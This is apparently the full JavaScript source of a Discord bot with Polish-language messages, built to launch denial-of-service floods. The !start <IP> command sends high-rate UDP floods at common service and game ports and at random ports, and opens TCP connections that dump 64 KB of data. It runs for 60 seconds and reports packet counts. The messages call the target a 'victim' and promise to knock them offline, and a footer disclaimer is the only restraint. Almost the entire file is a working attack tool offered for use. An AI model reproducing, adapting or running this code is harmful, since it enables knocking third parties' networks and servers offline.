const { Client, GatewayIntentBits, EmbedBuilder } = require('discord.js');
const dgram = require('dgram');
const net = require('net');

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.MessageContent,
        GatewayIntentBits.GuildMessages
    ]
});

let attackActive = false;
let attackInterval = null;
let packetCount = 0;
let currentTarget = null;

function stopAttack() {
    attackActive = false;
    if (attackInterval) clearInterval(attackInterval);
    packetCount = 0;
    currentTarget = null;
}

function launchAttack(targetIP, messageChannel) {
    packetCount = 0;
    currentTarget = targetIP;
    
    const udpSocket = dgram.createSocket('udp4');
    const floodPacket = Buffer.alloc(4096, 'X');
    
    attackInterval = setInterval(() => {
        if (!attackActive || currentTarget !== targetIP) return;
        
        for (let i = 0; i < 500; i++) {
            // Główne porty
            udpSocket.send(floodPacket, 0, floodPacket.length, 53, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 80, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 443, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 3478, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 25565, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 19132, targetIP);
            
            // Losowe porty
            const randomPort = Math.floor(Math.random() * 65535);
            udpSocket.send(floodPacket, 0, floodPacket.length, randomPort, targetIP);
            
            // TCP flood
            const socket = new net.Socket();
            socket.connect(80, targetIP, () => {
                socket.write(Buffer.alloc(65535, 'F'));
            });
            socket.on('error', () => {});
            setTimeout(() => socket.destroy(), 50);
            
            packetCount++;
        }
    }, 1);
}

client.on('messageCreate', async (message) => {
    if (message.author.bot) return;

    // Komenda !start
    if (message.content.startsWith('!start')) {
        const args = message.content.split(' ');
        const targetIP = args[1];
        
        if (!targetIP) {
            const embed = new EmbedBuilder()
                .setColor(0xFF0000)
                .setTitle('❌ BŁĄD')
                .setDescription('Podaj IP ofiary!\n`!start <IP>`')
                .setFooter({ text: 'Przykład: !start 192.168.1.50' });
            return message.reply({ embeds: [embed] });
        }
        
        const ipRegex = /^(\d{1,3}\.){3}\d{1,3}$/;
        if (!ipRegex.test(targetIP)) {
            const embed = new EmbedBuilder()
                .setColor(0xFF0000)
                .setTitle('❌ BŁĘDNY IP')
                .setDescription('Podany adres IP jest niepoprawny!');
            return message.reply({ embeds: [embed] });
        }
        
        if (attackActive) {
            stopAttack();
            await message.reply('🛑 Zatrzymano poprzedni atak');
            await new Promise(r => setTimeout(r, 1000));
        }
        
        attackActive = true;
        
        const embed = new EmbedBuilder()
            .setColor(0xFF0000)
            .setTitle('💣 ATAK ROZPOCZĘTY 💣')
            .setDescription(`**Cel:** ${targetIP}\n**Status:** 🔥 AKTYWNY 🔥`)
            .addFields(
                { name: '📦 Pakiety/sek', value: '~25,000', inline: true },
                { name: '⏱️ Czas trwania', value: '60 sekund', inline: true },
                { name: '💀 Efekt', value: 'WYJEBANIE Z NETU', inline: true }
            )
            .setFooter({ text: 'Aby zatrzymać wpisz !stop' })
            .setTimestamp();
        
        await message.reply({ embeds: [embed] });
        
        launchAttack(targetIP, message.channel);
        
        setTimeout(() => {
            if (attackActive && currentTarget === targetIP) {
                stopAttack();
                const stopEmbed = new EmbedBuilder()
                    .setColor(0x00FF00)
                    .setTitle('🛑 ATAK ZAKOŃCZONY 🛑')
                    .setDescription(`**Cel:** ${targetIP}\n**Wysłano:** ~${packetCount} pakietów`)
                    .setFooter({ text: 'Atak zakończony automatycznie' });
                message.channel.send({ embeds: [stopEmbed] });
            }
        }, 60000);
    }
    
    // Komenda !stop
    if (message.content === '!stop') {
        if (attackActive) {
            stopAttack();
            const embed = new EmbedBuilder()
                .setColor(0x00FF00)
                .setTitle('🛑 ATAK ZATRZYMANY')
                .setDescription(`Wysłano ~${packetCount} pakietów`);
            message.reply({ embeds: [embed] });
        } else {
            const embed = new EmbedBuilder()
                .setColor(0xFF0000)
                .setTitle('❌ BRAK AKTYWNEGO ATAKU');
            message.reply({ embeds: [embed] });
        }
    }
    
    // Komenda !status
    if (message.content === '!status') {
        if (attackActive) {
            const embed = new EmbedBuilder()
                .setColor(0xFF6600)
                .setTitle('🎯 ATAK AKTYWNY')
                .setDescription(`**Cel:** ${currentTarget}\n**Pakiety:** ~${packetCount}\n**Czas:** aktywny`);
            message.reply({ embeds: [embed] });
        } else {
            const embed = new EmbedBuilder()
                .setColor(0x00FF00)
                .setTitle('💤 BRAK ATAKU');
            message.reply({ embeds: [embed] });
        }
    }
    
    // Komenda !help
    if (message.content === '!help') {
        const embed = new EmbedBuilder()
            .setColor(0x0099FF)
            .setTitle('📖 KOMENDY BOTA')
            .setDescription('Oto lista dostępnych komend:')
            .addFields(
                { name: '`!start <IP>`', value: 'Rozpoczyna atak na podane IP', inline: false },
                { name: '`!stop`', value: 'Zatrzymuje aktualny atak', inline: false },
                { name: '`!status`', value: 'Sprawdza status ataku', inline: false },
                { name: '`!help`', value: 'Wyświetla tę pomoc', inline: false }
            )
            .setFooter({ text: '⚠️ Używaj tylko na własnych serwerach!' });
        message.reply({ embeds: [embed] });
    }
});

client.login(process.env.TOKEN);